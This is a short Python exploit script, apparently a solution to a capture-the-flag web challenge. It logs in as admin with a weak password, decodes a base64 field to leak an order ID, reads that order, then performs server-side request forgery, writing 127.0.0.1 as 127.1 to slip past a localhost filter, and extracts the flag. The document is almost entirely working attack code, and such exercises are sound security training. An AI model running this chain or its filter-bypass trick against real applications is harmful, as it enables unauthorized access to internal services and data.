import base64, json, re
from h import login, ssrf
from race import raw_post, raw_get, txt

s = login("admin","123456")
st,hd,bd = raw_post("/api/export","{}",cookie="session="+s.cookies.get("session"))
j = json.loads(txt(bd))
oid = base64.b64decode(j["context"]).decode().split(":",1)[1]
print("[1] context ->", base64.b64decode(j["context"]).decode(), "order_id=", oid)

st,hd,bd = raw_get(f"/api/order/{oid}", cookie="session="+s.cookies.get("session"))
d = json.loads(txt(bd)); print("[2] /api/order ->", d["receipt_ref"], "| remark =", d["remark"])

r = ssrf(s, d["receipt_ref"].replace("127.0.0.1","127.1"))
print("[3] SSRF ->", r)
print("[4] FLAG =", re.search(r"ISCTF\{[^}]+\}", r.get("body","")).group(0))
